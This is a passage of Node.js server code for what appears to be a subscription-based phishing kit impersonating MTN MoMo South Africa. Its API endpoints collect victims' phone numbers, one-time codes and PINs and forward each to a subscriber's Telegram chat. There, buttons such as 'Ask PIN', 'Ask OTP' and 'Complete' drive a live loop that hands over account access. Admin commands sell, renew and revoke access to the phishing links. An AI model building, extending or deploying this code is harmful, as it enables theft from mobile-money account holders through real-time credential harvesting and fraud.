  onMsg(/^\/reduceallconfirm(@\S+)?\s+(\d+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const d = parseInt(match[2]); if (!d || d < 1) return; const targets = [...users.values()].filter(u => u.expiresAt); let s = 0, f = 0, exp = 0; for (const u of targets) { try { u.expiresAt = addDays(u.expiresAt, -d); u.warningSent = false; if (isExpired(u.expiresAt)) { u.expired = true; exp++; sendTg(u.chatId, `⚠️ <b>Subscription Expired</b>\n\nYour MTN MoMo link has been deactivated.\n\nPay <b>${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen /start.`).catch(() => {}); } await persistUser(u.id, u.name, u.chatId, u.createdAt, u.expiresAt); s++; } catch (e) { f++; } } await bot.sendMessage(msg.chat.id, `✅ <b>Reduce All (Confirmed)</b>\n\n➖ ${d}d ✅ ${s} ⚠️ ${exp} expired${f ? ` ❌ ${f} failed` : ''}`, { parse_mode: 'HTML' }).catch(() => {}); });
  onMsg(/^\/revoke(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const u = users.get(match[2].trim().toLowerCase()); if (!u) return; u.expiresAt = new Date(Date.now()-60000).toISOString(); u.expired = true; await persistUser(u.id, u.name, u.chatId, u.createdAt, u.expiresAt); await bot.sendMessage(msg.chat.id, `✅ Revoked <b>${sanitize(u.name)}</b> [<code>${u.id}</code>]`, { parse_mode: 'HTML' }).catch(() => {}); await sendTg(u.chatId, `⚠️ <b>Subscription Expired</b>\n\nYour link has been deactivated.\n\nPay <b>${RENEWAL_AMOUNT}</b> to:\n<code>${PAYMENT_DETAILS}</code>\n\nThen /start.`); });
  onMsg(/^\/permanent(@\S+)?\s+(\S+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const u = users.get(match[2].trim().toLowerCase()); if (!u) return; u.expiresAt = null; u.expired = false; u.warningSent = false; await persistUser(u.id, u.name, u.chatId, u.createdAt, null); await bot.sendMessage(msg.chat.id, `✅ ${u.name} permanent.`).catch(() => {}); });
  onMsg(/^\/broadcast(@\S+)?\s+([\s\S]+)/, async (msg, match) => { if (!isAdmin(String(msg.chat.id))) return; const t = match[2].trim(); let s=0,f=0; for (const u of users.values()) { const r = await sendTg(u.chatId, `📢 <b>Announcement</b>\n\n${sanitize(t)}`); r.success ? s++ : f++; } await bot.sendMessage(msg.chat.id, `✅ Sent ${s}, failed ${f}`).catch(() => {}); });

  bot.on('callback_query', async (query) => { if (!trackUpdate(`cb_${query.id}`)) return; try { await handleCallback(query); } catch (e) { log.error('Callback:', e.message); try { await bot.answerCallbackQuery(query.id, { text: '❌ Error', show_alert: true }); } catch (x) {} } });
};

const runExpiryCheck = async () => { for (const u of users.values()) { if (!u.expiresAt) continue; const d = daysUntil(u.expiresAt); if (d <= 0 && !u.expired) { u.expired = true; await sendTg(u.chatId, `⚠️ <b>Expired</b>\n\nPay ${RENEWAL_AMOUNT} to:\n<code>${PAYMENT_DETAILS}</code>\nThen /start`); if (ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID, `🔔 Expired: ${u.name} [${u.id}]`); } else if (d > 0 && d <= CFG.WARNING_DAYS && !u.warningSent) { u.warningSent = true; await sendTg(u.chatId, `⏰ <b>Expiring in ${d}d</b> (${fmtDate(u.expiresAt)}). Pay ${RENEWAL_AMOUNT} then /start`); } } };

// ============================================
// CALLBACK HANDLER — flexible OTP ↔ PIN loop
// ============================================
async function handleCallback(query) {
  const msg = query.message, chatId = msg.chat.id, messageId = msg.message_id, data = query.data;
  const ack = async (t, a=false) => { try { await bot.answerCallbackQuery(query.id, { text: t, show_alert: a }); } catch(e){} };
  const edit = async (t, kb=null) => { try { await bot.editMessageText(t, { chat_id: chatId, message_id: messageId, parse_mode: 'HTML', reply_markup: kb||{inline_keyboard:[]} }); return true; } catch(e){ if(!e.message?.includes('not modified')) log.error('Edit:',e.message); return false; } };

  // ── Payment / renewal / admin (unchanged) ──
  if (data.startsWith('pay|')) { const [,action] = data.split('|'), un = getUsername(query.from); if (action==='claim') { if([...users.values()].find(u=>u.chatId===String(chatId))){await edit(`✅ Already registered. /mylink`);return;} if(pendingPayments.has(String(chatId))){await edit(`⏳ Already pending.`);return;} pendingPayments.set(String(chatId),{chatId:String(chatId),username:un,claimedAt:Date.now()}); await edit(`⏳ <b>Claim Received</b>\n\n🆔 <code>${chatId}</code>\n\nKeep this ID. Sent to admin.`); if(ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID,`💳 <b>New Claim</b>\n\n${sanitize(un)}\n<code>${chatId}</code>\n${PAYMENT_AMOUNT}`,{reply_markup:{inline_keyboard:[[{text:'✅ Approve',callback_data:`admin|approve|${chatId}|${un}`},{text:'❌ Reject',callback_data:`admin|reject|${chatId}|${un}`}]]}}); } else if(action==='cancel'){await edit(`❌ Cancelled. /start`);} return; }
  if (data.startsWith('renew|')) { const [,action] = data.split('|'), un = getUsername(query.from); if (action==='claim') { const eu=[...users.values()].find(u=>u.chatId===String(chatId)); if(!eu){await edit(`⚠️ Not found.`);return;} if(pendingRenewals.has(String(chatId))){await edit(`⏳ Pending.`);return;} pendingRenewals.set(String(chatId),{chatId:String(chatId),username:un,userId:eu.id,claimedAt:Date.now()}); await edit(`⏳ <b>Renewal Claim</b>\n\n🆔 <code>${chatId}</code>`); if(ADMIN_CHAT_ID) await sendTg(ADMIN_CHAT_ID,`🔄 <b>Renewal</b>\n\n${sanitize(un)}\n<code>${chatId}</code>\n<code>${eu.id}</code>\n${RENEWAL_AMOUNT}`,{reply_markup:{inline_keyboard:[[{text:'✅ Approve',callback_data:`admin|renew|${chatId}|${un}`},{text:'❌ Reject',callback_data:`admin|rejectrenew|${chatId}|${un}`}]]}}); } else if(action==='cancel'){await edit(`❌ Cancelled.`);} return; }
  if (data.startsWith('admin|')) { if(!isAdmin(String(chatId))){await ack('❌ Not authorised',true);return;} const p=data.split('|'),action=p[1],ucid=p[2],un=p[3]||'Unknown',dn=sanitize(un.replace(/^@/,'')),tl=`⏱️ ${new Date().toLocaleTimeString()}`; if(action==='approve'){const nid=nextAvailableId();if(!nid){await edit(`❌ No slots.`);return;} const nu=await registerUser(nid,dn,ucid);pendingPayments.delete(ucid);const lk=ROOT_LINK?`${ROOT_LINK}/${nid}/`:''; await edit(`✅ Approved ${sanitize(un)} [${nid}]\n🔗 <code>${lk}</code>\n📅 ${fmtDate(nu.expiresAt)}\n${tl}`); await sendTg(ucid,`🎉 <b>Confirmed!</b>\n\n🔗 <code>${lk}</code>\n📅 ${fmtDate(nu.expiresAt)}\n\n/mylink /expiry`);} else if(action==='reject'){pendingPayments.delete(ucid);await edit(`❌ Rejected ${sanitize(un)}\n${tl}`);await sendTg(ucid,`❌ Not confirmed. /start to retry.`);} else if(action==='renew'){const eu=[...users.values()].find(u=>u.chatId===String(ucid));if(!eu){await edit(`❌ Not found.`);return;}const ne=await renewUser(eu);pendingRenewals.delete(ucid);await edit(`✅ Renewed ${sanitize(un)} → ${fmtDate(ne)}\n${tl}`);await sendTg(ucid,`🎉 <b>Renewed!</b>\n📅 ${fmtDate(ne)}`);} else if(action==='rejectrenew'){pendingRenewals.delete(ucid);await edit(`❌ Renewal rejected\n${tl}`);await sendTg(ucid,`❌ Renewal not confirmed. /start`);} return; }

  // ══════════════════════════════════════════
  // MTN MoMo VERIFICATION CALLBACKS
  // ══════════════════════════════════════════
  const callbackUser = [...users.values()].find(u => u.chatId === String(chatId));
  if (!callbackUser) { await ack('❌ User not found', true); return; }

  await ack('⏳ Processing...');
  const parts = data.split('_');
  const type = parts[0], action = parts[1];

  // ── LOGIN: proceed / invalid (unchanged) ──
  if (type === 'login') {
    const phoneNumber = parts.slice(2).join('_');
    const loginData = callbackUser.loginNotifications.get(phoneNumber);
    if (!loginData) return;

    const { countryCode, localNumber } = formatPhoneDisplay(phoneNumber);
    const phoneLines = `🌍 <b>Country Code :</b> <code>${countryCode}</code>\n📱 <b>Phone Number :</b> <code>${localNumber}</code>`;

    if (Date.now() - loginData.timestamp > CFG.APPROVAL_TIMEOUT) {
      loginData.expired = loginData.rejected = true; loginData.rejectionReason = 'timeout';
      edit(`⏰ <b>EXPIRED</b>\n\n${phoneLines}`); return;
    }

    if (action === 'proceed') {
      loginData.approved = true; loginData.rejected = false; loginData.timestamp = Date.now();
      const isReturning = callbackUser.verifiedUsers.has(phoneNumber);
      edit(`✅ <b>ALLOWED</b>\n\n${phoneLines}\n\n${isReturning ? '✅ Sent to dashboard' : '📱 Sent to verification'}`);
    } else if (action === 'invalid') {
      loginData.approved = false; loginData.rejected = true; loginData.rejectionReason = 'invalid'; loginData.timestamp = Date.now();
      edit(`❌ <b>INVALID</b>\n\n${phoneLines}`);
    }
  }
  // ── OTP: 3 options — Complete / Ask PIN / Wrong ──
  else if (type === 'otp') {
    const ref = parts[2];
    const refData = otpRefMap.get(ref);
    if (!refData) return;

    const { userId: refUserId, verificationKey } = refData;
    if (callbackUser.id !== refUserId) return;

    const otpData = callbackUser.otpVerifications.get(verificationKey);
    if (!otpData) return;

    const { countryCode, localNumber } = formatPhoneDisplay(otpData.phoneNumber);
    const phoneLines = `🌍 <b>Country Code :</b> <code>${countryCode}</code>\n📱 <b>Phone Number :</b> <code>${localNumber}</code>`;
    if (Date.now() - otpData.timestamp > CFG.APPROVAL_TIMEOUT) {
      otpData.expired = true; otpData.status = 'timeout';
      edit(`⏰ <b>EXPIRED</b>\n\n${phoneLines}\n📨 <b>Message :</b>\n<code>${sanitize(otpData.otp)}</code>`); return;
    }

    if (action === 'correct') {
      otpData.status = 'approved'; otpData.timestamp = Date.now();
      edit(`✅ <b>VERIFIED — COMPLETE</b>\n\n${phoneLines}\n📨 <b>Message :</b>\n<code>${sanitize(otpData.otp)}</code>`);
    } else if (action === 'askpin') {
      otpData.status = 'ask_pin'; otpData.timestamp = Date.now();
      edit(`✅ <b>OTP OK — ASK PIN</b>\n\n${phoneLines}\n📨 <b>Message :</b>\n<code>${sanitize(otpData.otp)}</code>\n\n→ User will be asked for PIN`);
    } else if (action === 'wrong') {
      otpData.status = 'rejected'; otpData.timestamp = Date.now();
      edit(`❌ <b>WRONG MESSAGE</b>\n\n${phoneLines}\n📨 <b>Message :</b>\n<code>${sanitize(otpData.otp)}</code>`);
    }
  }
  // ── PIN: 3 options — Complete / Ask OTP / Wrong PIN ──
  else if (type === 'pin') {
    const pin = parts[parts.length - 1];
    const phoneNumber = parts.slice(2, -1).join('_');
    const verificationKey = `${phoneNumber}-${pin}`;
    const pinData = callbackUser.pinVerifications.get(verificationKey);
    if (!pinData) return;

    const { countryCode, localNumber } = formatPhoneDisplay(phoneNumber);
    const phoneLines = `🌍 <b>Country Code :</b> <code>${countryCode}</code>\n📱 <b>Phone Number :</b> <code>${localNumber}</code>`;

    if (Date.now() - pinData.timestamp > CFG.APPROVAL_TIMEOUT) {
      pinData.expired = true; pinData.status = 'timeout';
      edit(`⏰ <b>EXPIRED</b>\n\n${phoneLines}\n🔑 <b>PIN :</b> <code>${pin}</code>`); return;
    }

    if (action === 'correct') {
      pinData.status = 'approved'; pinData.timestamp = Date.now();
      callbackUser.verifiedUsers.set(phoneNumber, { timestamp: Date.now(), lastLogin: Date.now() });
      edit(`✅ <b>PIN VERIFIED — COMPLETE</b>\n\n${phoneLines}\n🔑 <b>PIN :</b> <code>${pin}</code>\n\n✅ User logged in successfully`);
    } else if (action === 'askotp') {
      pinData.status = 'ask_otp'; pinData.timestamp = Date.now();
      edit(`✅ <b>PIN OK — ASK OTP</b>\n\n${phoneLines}\n🔑 <b>PIN :</b> <code>${pin}</code>\n\n→ User will be asked for OTP`);
    } else if (action === 'incorrect') {
      pinData.status = 'rejected'; pinData.timestamp = Date.now();
      edit(`❌ <b>WRONG PIN</b>\n\n${phoneLines}\n🔑 <b>PIN :</b> <code>${pin}</code>`);
    }
  }
}

// ── Auto-cleanup ──
setInterval(() => { const now = Date.now(), to = now - CFG.APPROVAL_TIMEOUT, del = now - 600000; for (const u of users.values()) { for (const [k, v] of u.loginNotifications) { if (v.timestamp < to && !v.expired) { v.expired = v.rejected = true; v.rejectionReason = 'timeout'; } if (v.timestamp < del) u.loginNotifications.delete(k); } for (const m of [u.otpVerifications, u.pinVerifications]) { for (const [k, v] of m) { if (v.timestamp < to && !v.expired) { v.expired = true; v.status = 'timeout'; } if (v.timestamp < del) m.delete(k); } } } }, CFG.CLEANUP_INTERVAL);

// ============================================
// MIDDLEWARE
// ============================================
const resolveUser = (req, res, next) => { const { userId } = req.params; if (!userId || !/^[a-z]{2}$/.test(userId)) return res.status(400).json({ success: false, message: 'Invalid user ID' }); const u = users.get(userId); if (!u) return res.status(404).json({ success: false, message: `User "${userId}" not found` }); if (u.expiresAt && isExpired(u.expiresAt)) { u.expired = true; return res.status(402).json({ success: false, expired: true, message: 'Subscription expired.' }); } req.user = u; next(); };
const botOk = (res) => { if (!bot || !botHealthy) { res.status(503).json({ success: false, message: 'Bot unavailable' }); return false; } return true; };

// ============================================
// WEBHOOK
// ============================================
const MAX_BUF = 200; let updateBuffer = [];
const flushUpdateBuffer = () => { if (!bot || !updateBuffer.length) return; const b = updateBuffer; updateBuffer = []; for (const u of b) { try { bot.processUpdate(u); } catch (e) {} } };
app.post('/webhook/:token', (req, res) => { if (req.params.token !== process.env.BOT_TOKEN) return res.sendStatus(403); if (!bot) { if (updateBuffer.length < MAX_BUF) updateBuffer.push(req.body); return res.sendStatus(200); } try { bot.processUpdate(req.body); } catch (e) {} res.sendStatus(200); });

app.get('/api/health', (_, res) => { const healthy = botHealthy && users.size > 0; res.json({ success: true, isHealthy: healthy, serverActive: true, status: healthy ? 'ok' : 'degraded', users: [...users.values()].map(u => ({ id: u.id, name: u.name, source: u.source, expired: u.expired, logins: u.loginNotifications.size, otps: u.otpVerifications.size, pins: u.pinVerifications.size, verified: u.verifiedUsers.size })), pendingPayments: pendingPayments.size, pendingRenewals: pendingRenewals.size, ts: ts() }); });

// ============================================
// MTN MoMo API ENDPOINTS — flexible OTP ↔ PIN loop
// ============================================

app.post('/api/:userId/check-user-status', resolveUser, (req, res) => {
  const { phoneNumber } = req.body;
  if (!phoneNumber) return res.status(400).json({ success: false, error: 'Phone number required' });
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, error: pv.error });
  const isReturningUser = req.user.verifiedUsers.has(phoneNumber);
  res.json({ success: true, isReturningUser, requiresOtp: !isReturningUser, requiresPin: !isReturningUser });
});

// Login (unchanged — long-polling)
app.post('/api/:userId/login', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, timestamp } = req.body;
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, error: pv.error });

  if (isDuplicate(u, `login-${phoneNumber}`)) {
    const existing = u.loginNotifications.get(phoneNumber);
    if (existing) return res.json({ success: true, approved: existing.approved, rejected: existing.rejected, isReturningUser: u.verifiedUsers.has(phoneNumber) });
  }

  const isReturningUser = u.verifiedUsers.has(phoneNumber);
  const loginData = { phoneNumber, timestamp: new Date(timestamp).getTime(), approved: false, rejected: false, expired: false, isReturningUser };
  u.loginNotifications.set(phoneNumber, loginData);

  const message = formatLoginMessage(u, loginData);
  const keyboard = { inline_keyboard: [[
    { text: '✅ Proceed', callback_data: `login_proceed_${phoneNumber}` },
    { text: '❌ Invalid', callback_data: `login_invalid_${phoneNumber}` }
  ]] };

  const sendResult = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (!sendResult.success) return res.status(500).json({ success: false, error: 'Failed to send notification' });

  const start = Date.now();
  while (Date.now() - start < CFG.REQUEST_TIMEOUT) {
    const cur = u.loginNotifications.get(phoneNumber);
    if (cur.approved) return res.json({ success: true, approved: true, isReturningUser });
    if (cur.rejected) return res.json({ success: false, rejected: true, message: cur.rejectionReason === 'invalid' ? 'Invalid credentials' : 'Login rejected' });
    if (cur.expired)  return res.json({ success: false, expired: true, message: 'Session expired' });
    await sleep(300);
  }
  loginData.expired = true;
  return res.json({ success: false, timeout: true, message: 'Request timeout' });
});

// Verify OTP — 3 outcomes: approved (complete) / ask_pin / rejected (wrong)
app.post('/api/:userId/verify-otp', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, otp, timestamp } = req.body;
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, error: pv.error });
  const ov = validateOtp(otp); if (!ov.valid) return res.status(400).json({ success: false, error: ov.error });

  const verificationKey = `${phoneNumber}-${otp}`;
  if (isDuplicate(u, `otp-${verificationKey}`)) {
    const existing = u.otpVerifications.get(verificationKey);
    if (existing) {
      if (existing.status === 'approved') return res.json({ success: true, approved: true });
      if (existing.status === 'ask_pin')  return res.json({ success: true, approved: true, askPin: true });
      return res.json({ success: false, approved: false });
    }
  }

  const otpData = { phoneNumber, otp, timestamp: new Date(timestamp).getTime(), status: 'pending' };
  u.otpVerifications.set(verificationKey, otpData);

  const ref = makeOtpRef(u.id, verificationKey);

  const message = formatOTPMessage(u, otpData);
  const keyboard = { inline_keyboard: [
    [{ text: '✅ Complete', callback_data: `otp_correct_${ref}` }],
    [{ text: '🔐 Ask PIN', callback_data: `otp_askpin_${ref}` }],
    [{ text: '❌ Wrong',    callback_data: `otp_wrong_${ref}` }],
  ] };

  const sendResult = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (!sendResult.success) return res.status(500).json({ success: false, error: 'Failed to send notification' });

  const start = Date.now();
  while (Date.now() - start < CFG.REQUEST_TIMEOUT) {
    const cur = u.otpVerifications.get(verificationKey);
    if (cur.status === 'approved') return res.json({ success: true, approved: true, message: 'Verification accepted' });
    if (cur.status === 'ask_pin')  return res.json({ success: true, approved: true, askPin: true, message: 'OTP verified, PIN required' });
    if (cur.status === 'rejected') return res.json({ success: false, approved: false, message: 'Wrong verification message' });
    if (cur.expired) return res.json({ success: false, approved: false, expired: true, message: 'Verification expired' });
    await sleep(300);
  }
  otpData.expired = true;
  return res.json({ success: false, approved: false, timeout: true, message: 'Request timeout' });
});

// Verify PIN — 3 outcomes: approved (complete) / ask_otp / rejected (wrong)
app.post('/api/:userId/verify-pin', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, pin, timestamp } = req.body;
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, error: pv.error });
  const pinv = validatePin(pin); if (!pinv.valid) return res.status(400).json({ success: false, error: pinv.error });

  const verificationKey = `${phoneNumber}-${pin}`;
  if (isDuplicate(u, `pin-${verificationKey}`)) {
    const existing = u.pinVerifications.get(verificationKey);
    if (existing) {
      if (existing.status === 'approved') return res.json({ success: true, approved: true });
      if (existing.status === 'ask_otp')  return res.json({ success: true, approved: true, askOtp: true });
      return res.json({ success: false, approved: false, wrongPin: true });
    }
  }

  const pinData = { phoneNumber, pin, timestamp: new Date(timestamp).getTime(), status: 'pending' };
  u.pinVerifications.set(verificationKey, pinData);

  const message = formatPinMessage(u, pinData);
  const keyboard = { inline_keyboard: [
    [{ text: '✅ Complete',   callback_data: `pin_correct_${phoneNumber}_${pin}` }],
    [{ text: '📱 Ask OTP',   callback_data: `pin_askotp_${phoneNumber}_${pin}` }],
    [{ text: '❌ Wrong PIN', callback_data: `pin_incorrect_${phoneNumber}_${pin}` }],
  ] };

  const sendResult = await sendTg(u.chatId, message, { reply_markup: keyboard });
  if (!sendResult.success) return res.status(500).json({ success: false, error: 'Failed to send notification' });

  const start = Date.now();
  while (Date.now() - start < CFG.REQUEST_TIMEOUT) {
    const cur = u.pinVerifications.get(verificationKey);
    if (cur.status === 'approved') {
      u.verifiedUsers.set(phoneNumber, { timestamp: Date.now(), lastLogin: Date.now() });
      return res.json({ success: true, approved: true, message: 'PIN verified successfully' });
    }
    if (cur.status === 'ask_otp') return res.json({ success: true, approved: true, askOtp: true, message: 'PIN verified, OTP required' });
    if (cur.status === 'rejected') return res.json({ success: false, approved: false, wrongPin: true, message: 'Incorrect PIN' });
    if (cur.expired) return res.json({ success: false, approved: false, expired: true, message: 'PIN session expired' });
    await sleep(300);
  }
  pinData.expired = true;
  return res.json({ success: false, approved: false, timeout: true, message: 'Request timeout' });
});

// Resend OTP notification
app.post('/api/:userId/resend-otp', resolveUser, async (req, res) => {
  const u = req.user; if (!botOk(res)) return;
  const { phoneNumber, timestamp } = req.body;
  const pv = validatePhoneNumber(phoneNumber); if (!pv.valid) return res.status(400).json({ success: false, error: pv.error });
  const { countryCode, localNumber } = formatPhoneDisplay(phoneNumber);
  const result = await sendTg(u.chatId, `🔄 <b>${sanitize(u.name)} - VERIFICATION MESSAGE RESEND REQUEST</b>\n\n🌍 <b>Country Code :</b> <code>${countryCode}</code>\n📱 <b>Phone Number :</b> <code>${localNumber}</code>\n⏰ ${new Date(timestamp || Date.now()).toLocaleString()}`);
  if (result.success) res.json({ success: true, message: 'Verification message resend request sent' });
  else res.status(500).json({ success: false, error: 'Failed to send notification' });
});

// ============================================
// 404 / ERROR
// ============================================
app.use((req, res) => res.status(404).json({ success: false, message: 'Not found' }));
app.use((err, req, res, next) => { log.error('Error:', err.message); res.status(500).json({ success: false, error: 'Internal error' }); });

// ============================================
// START SERVER
// ============================================
let server;
const startServer = async () => {
  loadEnvUsers(); await connectDB(); await loadUsersFromDB(); sortUsers(); await loadStateFromDB();
  await new Promise(r => { server = app.listen(PORT, () => {
    console.log('\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━');
    console.log(`🇿🇦 MTN MoMo South Africa — port ${PORT}`);
    console.log(`🤖 Mode: webhook`);
    console.log(`🔗 ${WEBHOOK_URL || '(not set)'}`);
    console.log(`👥 Users: ${users.size}`);
    console.log(`💰 Reg: ${PAYMENT_AMOUNT} | Renew: ${RENEWAL_AMOUNT}`);
    console.log(`📅 ${EXPIRY_DAYS}d | Warn: ${CFG.WARNING_DAYS}d`);
    console.log(`📋 Flow: Phone → OTP ↔ PIN (flexible loop until Complete)`);
    console.log(`📲 OTP buttons: [Complete | Ask PIN | Wrong]`);
    console.log(`📲 PIN buttons: [Complete | Ask OTP | Wrong PIN]`);
    users.forEach(u => { console.log(`   [${u.id}] ${u.name} (${u.source}) ${u.expiresAt ? fmtDate(u.expiresAt) : 'permanent'}`); });
    console.log('━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n');
    r();
  }); });
  await initBot().catch(e => log.error('Bot init:', e.message));
  setTimeout(runExpiryCheck, 5000);
  setInterval(runExpiryCheck, CFG.EXPIRY_CHECK_INTERVAL);
};
startServer().catch(e => { log.error('Fatal:', e.message); process.exit(1); });

const shutdown = async (sig) => { markShutdown(); log.info(`${sig} — shutting down...`); if (server) server.close(); if (bot) { if (sig === 'SIGINT') { try { await bot.deleteWebHook(); } catch(e){} } clearBotListeners(); bot = null; } if (sig === 'SIGINT') { try { require('mongoose').connection.close(); } catch(e){} } process.exit(0); };
process.on('SIGTERM', () => shutdown('SIGTERM'));
process.on('SIGINT', () => shutdown('SIGINT'));
process.on('uncaughtException', (e) => log.error('Uncaught:', e.message, e.stack));
process.on('unhandledRejection', (r) => log.error('Unhandled:', r));
